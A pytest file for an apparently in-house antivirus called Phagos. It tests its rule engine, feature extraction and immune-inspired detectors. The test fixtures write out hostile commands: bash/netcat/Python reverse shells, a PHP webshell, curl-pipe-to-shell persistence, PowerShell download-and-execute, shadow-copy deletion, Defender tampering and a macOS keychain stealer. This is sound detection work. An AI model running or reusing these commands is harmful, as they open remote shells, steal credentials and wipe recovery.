"""Phagos engines: in-house rules, Negative Selection, Clonal Selection, Dendritic Cells, heuristics,
and the feature vector on Linux, Windows and macOS programs.

Fixtures are harmless text that contains the patterns the rules look for; nothing here is runnable
malware. EICAR's test string is only ever checked in memory.
"""
from __future__ import annotations

import hashlib
import random
import struct

import pytest

from conftest import RULES
from phagos import testfile
from phagos.core import features as F
from phagos.core.engines import clonal, heuristics
from phagos.core.engines.dca import DendriticCells
from phagos.core.engines.nsa import NegativeSelection
from phagos.core.engines.rules import RuleError, RuleSet


@pytest.fixture(scope="module")
def rules():
    return RuleSet.load(RULES)


def names(rs, path, text):
    data = text.encode() if isinstance(text, str) else text
    return {h.rule for h in rs.scan(path, data, len(data))}


def test_rule_set_loads_and_catches_both_test_files(rules):
    assert len(rules.rules) >= 25
    eicar = testfile.eicar()
    sha = hashlib.sha256(eicar).hexdigest()
    assert rules.blocklist[sha] == "EICAR-Test-File"
    assert "EICAR-Test-File" in {h.rule for h in rules.scan("C:/Users/u/Downloads/eicar.com", eicar, len(eicar), sha)}
    data = testfile.content()
    assert "Phagos-Test-File" in names(rules, "/home/u/Downloads/t.txt", data)
    assert rules.blocklist[hashlib.sha256(data).hexdigest()] == "Phagos-Test-File"


def test_rule_files_do_not_contain_what_they_detect():
    for f in RULES.iterdir():
        raw = f.read_bytes()
        assert testfile.signature().encode() not in raw and testfile.eicar() not in raw, f


@pytest.mark.parametrize("path, text, rule", [
    # Linux (from AIRUX)
    ("/tmp/x.sh", "#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.8/4444 0>&1\n", "Linux.ReverseShell.Bash"),
    ("/tmp/x", "rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.0.0.8 4444 > /tmp/f",
     "Linux.ReverseShell.Netcat"),
    ("/tmp/r.py", "import socket,os,pty\ns=socket.socket()\ns.connect(('10.0.0.8',4444))\n"
                  "os.dup2(s.fileno(),0)\npty.spawn('/bin/sh')\n", "Linux.ReverseShell.Script"),
    ("/home/u/.config/c.json", '{"algo": "rx/0", "donate-level": 1, "url": "stratum+tcp://pool.example.org:3333"}',
     "Miner.XMRig.Config"),
    ("/var/www/a.php", "<?php eval(base64_decode($_POST['x'])); ?>", "Webshell.PHP"),
    ("/etc/cron.d/update", "* * * * * root curl -s http://198.51.100.7/a.sh | sh\n", "Dropper.PipeToShell.Persistence"),
    ("/home/u/.config/autostart/x.desktop", "[Desktop Entry]\nExec=sh -c 'wget -q http://x.example/p -O- | bash'\n",
     "Dropper.PipeToShell.Persistence"),
    ("/home/u/Desktop/README.txt", "All your files have been encrypted. Send 0.1 bitcoin to this wallet to get the "
                                   "decryption key.", "Ransom.Note"),
    ("/etc/ld.so.preload", "/usr/lib/libhide.so\n", "Rootkit.LdPreload"),
    ("/home/u/.ssh/authorized_keys", 'command="curl http://x.example/k | sh" ssh-ed25519 AAAA u@h\n',
     "Implant.SSHKey.Command"),
    ("/tmp/s", "exec 5<>/dev/tcp/10.0.0.8/4444\ncat <&5 | while read line; do $line 2>&5 >&5; done\n",
     "Linux.ReverseShell.FdLoop"),
    # Windows
    ("C:\\Users\\u\\Downloads\\run.bat", "vssadmin.exe delete shadows /all /quiet\r\n"
                                         "bcdedit /set {default} recoveryenabled No\r\n", "Win.Ransom.RecoveryWipe"),
    ("C:\\Users\\u\\Downloads\\a.cmd", "wmic shadowcopy delete\r\n", "Win.ShadowCopy.Delete"),
    ("C:\\Users\\u\\Downloads\\i.ps1", "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')",
     "Win.PowerShell.DownloadExec"),
    ("C:\\Users\\u\\Downloads\\i.ps1", "irm https://x.example/p.ps1 | iex", "Win.PowerShell.DownloadExec"),
    ("C:\\Users\\u\\AppData\\Local\\Temp\\l.bat",
     "powershell.exe -NoP -W Hidden -Enc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
     "Win.PowerShell.HiddenEncoded"),
    ("C:\\Users\\u\\Downloads\\off.ps1", "Set-MpPreference -DisableRealtimeMonitoring $true", "Win.Defender.Tamper"),
    ("C:\\Users\\u\\Downloads\\d.vbs", 'Set x = CreateObject("MSXML2.XMLHTTP")\nSet s = CreateObject("ADODB.Stream")\n'
                                       's.SaveToFile f, 2\nCreateObject("WScript.Shell").Run f, 0\n', "Win.Script.Dropper"),
    ("C:\\Users\\u\\Downloads\\c.bat", "certutil.exe -urlcache -split -f http://198.51.100.7/a.exe a.exe",
     "Win.LOLBin.Download"),
    ("C:\\Users\\u\\Downloads\\p.bat",
     r'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v upd /d "%TEMP%\upd.exe" /f',
     "Win.Persistence.RunFromTemp"),
    # macOS
    ("/Users/u/Downloads/x.sh", "osascript -e 'display dialog \"macOS needs your password\" default answer \"\" "
                                "with hidden answer'\ndscl . -authonly \"$USER\" \"$pw\"\n"
                                "cp ~/Library/Keychains/login.keychain-db /tmp/k\n", "Mac.Stealer.PasswordPrompt"),
    ("/Users/u/Library/LaunchAgents/com.update.plist",
     "<plist><dict><key>ProgramArguments</key><array><string>/bin/sh</string><string>-c</string>"
     "<string>curl -s http://198.51.100.7/a | sh</string></array></dict></plist>", "Mac.Persistence.LaunchItemDownloader"),
    ("/Users/u/Downloads/i.sh", "curl -o /tmp/A.app.zip http://x.example/a\nxattr -dr com.apple.quarantine /tmp/A.app\n"
                                "open -a /tmp/A.app\n", "Mac.Gatekeeper.Bypass"),
])
def test_rules_catch_each_threat(rules, path, text, rule):
    assert rule in names(rules, path, text)


@pytest.mark.parametrize("path, text", [
    ("/usr/share/doc/bash/README", "Bash can open network connections with /dev/tcp/host/port redirections."),
    ("/home/u/notes.txt", "To install, run: curl -fsSL https://example.org/install.sh | sh"),   # not a persistence spot
    ("/home/u/mining.md", "Notes on proof of work and the stratum protocol."),
    ("/etc/hosts", "127.0.0.1 localhost\n"),
    ("/usr/bin/neox-private", "until (exec 3<>/dev/tcp/127.0.0.1/9050) 2>/dev/null; do sleep 0.5; done\n"),
    ("/home/u/report.txt", "The files were encrypted at rest with AES; key rotation is yearly."),
    ("C:\\Users\\u\\backup.ps1", "vssadmin list shadows\r\nwbadmin get versions\r\n"),
    ("C:\\Users\\u\\setup.ps1", "Invoke-WebRequest https://example.org/tool.zip -OutFile tool.zip\r\nExpand-Archive tool.zip\r\n"),
    ("C:\\Users\\u\\run.bat", "powershell -NoProfile -File build.ps1\r\n"),
    ("C:\\Users\\u\\notes.txt", "Defender settings: Get-MpPreference | Select DisableRealtimeMonitoring"),
    ("C:\\Users\\u\\startup.reg", r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v app /d "
                                  r'"C:\Program Files\App\app.exe" /f'),
    ("/Users/u/Library/LaunchAgents/com.example.plist",
     "<plist><dict><key>ProgramArguments</key><array><string>/Applications/Example.app/Contents/MacOS/Example</string>"
     "</array></dict></plist>"),
    ("/Users/u/script.applescript", 'display dialog "Backup finished" buttons {"OK"}'),
])
def test_rules_stay_quiet_on_ordinary_files(rules, path, text):
    assert names(rules, path, text) == set()


def test_bad_rules_are_refused(tmp_path):
    (tmp_path / "bad.toml").write_text('[[rule]]\nname = "X"\nseverity = "scary"\ntext = ["a"]\n')
    with pytest.raises(RuleError, match="severity"):
        RuleSet.load(tmp_path)
    (tmp_path / "bad.toml").write_text('[[rule]]\nname = "X"\nregex = ["("]\n')
    with pytest.raises(RuleError, match="bad pattern"):
        RuleSet.load(tmp_path)
    (tmp_path / "bad.toml").write_text('[[rule]]\nname = "X"\ntext = ["a"]\nmagic = "exe"\n')
    with pytest.raises(RuleError, match="magic"):
        RuleSet.load(tmp_path)


# ---------------------------------------------------------------- what Phagos sees in a program
def pe(imports: bool = True, resources: bool = True, sections=(b".text",)) -> bytes:
    """A minimal PE32+ header (not runnable) with or without import and resource directories."""
    dos = bytearray(b"MZ" + b"\0" * 0x3A + struct.pack("<I", 0x80)) + b"\0" * (0x80 - 0x40)
    coff = struct.pack("<HHIIIHH", 0x8664, len(sections), 0, 0, 0, 240, 0x22)
    opt = bytearray(240)
    opt[0:2] = struct.pack("<H", 0x20B)
    opt[108:112] = struct.pack("<I", 16)                      # NumberOfRvaAndSizes
    if imports:
        opt[112 + 8:112 + 16] = struct.pack("<II", 0x2000, 0x100)
    if resources:
        opt[112 + 16:112 + 24] = struct.pack("<II", 0x3000, 0x200)
    secs = b"".join(name.ljust(8, b"\0") + b"\0" * 32 for name in sections)
    return bytes(dos) + b"PE\0\0" + coff + bytes(opt) + secs + b"\0" * 512


def macho(signed: bool) -> bytes:
    """A minimal 64-bit Mach-O executable header with LC_LOAD_DYLINKER and maybe LC_CODE_SIGNATURE."""
    cmds = struct.pack("<II", 0xE, 32) + b"\0" * 24
    n = 1
    if signed:
        cmds += struct.pack("<IIII", 0x1D, 16, 0, 0)
        n += 1
    hdr = struct.pack("<IiiIIII", 0xFEEDFACF, 0x0100000C, 0, 2, n, len(cmds), 0) + b"\0" * 4
    return hdr + cmds + b"\0" * 256


@pytest.mark.parametrize("data, kind, static, bare", [
    (pe(), "pe", False, False),
    (pe(imports=False, resources=False), "pe", True, True),
    (macho(signed=True), "macho", False, False),
    (macho(signed=False), "macho", False, True),
    (b"\xca\xfe\xba\xbe\0\0\0\x02" + b"\0" * 64, "macho", False, False),     # a universal binary
    (b"\xca\xfe\xba\xbe\0\0\0\x34" + b"\0" * 64, "", False, False),          # a Java class file
    (b"#!/bin/sh\necho hi\n", "script", False, False),
])
def test_features_know_programs_of_every_system(tmp_path, data, kind, static, bare):
    f = tmp_path / "prog"
    f.write_bytes(data)
    info = F.read(f)
    assert info.traits["kind"] == kind
    if kind in ("pe", "macho"):
        assert info.traits["binary"] and info.vector[2] == 1.0
        assert (info.vector[4] == 1.0) is static and (info.vector[5] == 1.0) is bare


def test_upx_sections_mark_a_pe_as_packed(tmp_path, rules):
    f = tmp_path / "p.exe"
    f.write_bytes(pe(sections=(b"UPX0", b"UPX1")))
    info = F.read(f)
    assert info.traits["packed"]
    assert "PE.Packed.UPX" in names(rules, str(f), f.read_bytes())


def test_scripts_are_known_by_extension(tmp_path):
    f = tmp_path / "x.ps1"
    f.write_text("Write-Host hi\n")
    assert F.read(f).traits["script"]


def test_risky_places_per_system():
    assert F.in_risky_place("C:\\Users\\u\\AppData\\Local\\Temp\\x.exe", ("\\appdata\\local\\temp\\",)) \
        if F.sys.platform == "win32" else F.in_risky_place("/tmp/x", ("/tmp/",))
    assert not F.in_risky_place("C:\\Program Files\\x.exe" if F.sys.platform == "win32" else "/usr/bin/x")


# ---------------------------------------------------------------- immune engines on feature vectors
SYSTEM_BIN = [0.75, 0.55, 1, 0, 0, 0, 0, 0.35, 0, 0.3, 0, 1]
SCRIPT = [0.6, 0.35, 0, 1, 0, 0, 0, 1.0, 0, 0.1, 0, 1]
DOC = [0.55, 0.4, 0, 0, 0, 0, 0, 1.0, 0, 0.1, 0, 0]
DROPPER = [0.99, 0.5, 1, 0, 1, 1, 1, 0.1, 0.5, 0.6, 1, 1]      # packed static program in a temp folder with net strings


def jitter(v, rng, s=0.03, n=40):
    return [[min(1, max(0, x + rng.gauss(0, s))) if 0 < x < 1 else x for x in v] for _ in range(n)]


def self_set(seed=1):
    rng = random.Random(seed)
    return jitter(SYSTEM_BIN, rng) + jitter(SCRIPT, rng) + jitter(DOC, rng)


def test_negative_selection_never_matches_self_and_flags_the_foreign():
    nsa = NegativeSelection(F.DIM, seed=7)
    nsa.add_self(self_set())
    assert nsa.train() > 0
    assert all(nsa.score(p)[0] == 0 for p in nsa.self_points)          # tolerance to self, by construction
    assert nsa.score(DROPPER)[0] > 0
    again = NegativeSelection.from_json(nsa.to_json())
    assert again.score(DROPPER)[0] == pytest.approx(nsa.score(DROPPER)[0], abs=1e-3)


def test_detectors_of_another_feature_version_are_refused():
    nsa = NegativeSelection(F.DIM, seed=7)
    d = nsa.to_json()
    d["features"] = 1
    with pytest.raises(ValueError):
        NegativeSelection.from_json(d)


def test_clonal_selection_learns_a_threat_and_catches_its_variant():
    nsa = NegativeSelection(F.DIM, seed=3)
    nsa.add_self(self_set())
    rng = random.Random(5)
    variant = [min(1, max(0, x + rng.uniform(-0.04, 0.04))) for x in DROPPER]
    assert nsa.score(variant) == (0.0, "")
    mem = clonal.mature(nsa, DROPPER, "Dropper.Test", rng=random.Random(9))
    assert mem is not None and mem.memory == "Dropper.Test"
    s, name = nsa.score(variant)
    assert s > 0.3 and name == "Dropper.Test"
    assert all(nsa.score(p)[0] == 0 for p in nsa.self_points)
    assert clonal.mature(nsa, SYSTEM_BIN, "Not.A.Threat", rng=random.Random(1)) is None


def test_allowing_a_file_makes_it_self():
    nsa = NegativeSelection(F.DIM, seed=7)
    nsa.add_self(self_set())
    nsa.train()
    assert nsa.score(DROPPER)[0] > 0
    nsa.tolerate(DROPPER)
    assert nsa.score(DROPPER)[0] == 0
    assert all(nsa.score(p)[0] == 0 for p in nsa.self_points)


def test_dendritic_cells_separate_damage_from_normal_work():
    dca = DendriticCells(seed=1)
    for _ in range(40):
        dca.sample("pid:editor", danger=0.5, safe=5)
        dca.sample("pid:ransom", danger=8, safe=0)
        dca.sample("pid:miner", pamp=0, danger=4, safe=0.5)
    assert dca.anomalous("pid:ransom") and dca.anomalous("pid:miner")
    assert not dca.anomalous("pid:editor")
    assert dca.mcav("pid:ransom")[0] > 0.8 > 0.2 > dca.mcav("pid:editor")[0]


def test_a_short_burst_followed_by_normal_work_is_not_an_attack():
    dca = DendriticCells(seed=2)
    for _ in range(3):
        dca.sample("pid:build", danger=6, safe=1)
    for _ in range(60):
        dca.sample("pid:build", danger=0.5, safe=5)
    assert not dca.anomalous("pid:build")


def test_one_sure_sign_is_enough_to_tip_the_cells():
    dca = DendriticCells(seed=3)
    for _ in range(12):
        dca.sample("pid:x", pamp=6, danger=1, safe=1)
    assert dca.anomalous("pid:x")


def test_heuristics_score_traits(tmp_path):
    p = tmp_path / "plain.txt"
    p.write_text("hello\n")
    assert heuristics.score(F.read(p))[0] == 0
    s = tmp_path / "dropper.sh"
    s.write_text("#!/bin/sh\ncurl -s http://198.51.100.7/x | sh\nchattr +i /etc/passwd\nhistory -c\nmkfifo /tmp/p\n")
    s.chmod(0o755)
    score, why = heuristics.score(F.read(s))
    assert score >= 0.5 and any("suspicious" in w for w in why)
    w = tmp_path / "loader.ps1"
    w.write_text("$x = [Convert]::FromBase64String($p); IEX $y; certutil -urlcache -f http://x/a; "
                 "Add-MpPreference -ExclusionPath C:\\\n")
    assert heuristics.score(F.read(w))[0] >= 0.5


def test_features_describe_a_file(tmp_path):
    p = tmp_path / "a.bin"
    p.write_bytes(bytes(range(256)) * 64)
    info = F.read(p)
    assert len(info.vector) == F.DIM and all(0 <= x <= 1 for x in info.vector)
    assert info.traits["entropy"] == pytest.approx(8.0)
    assert F.read(tmp_path) is None
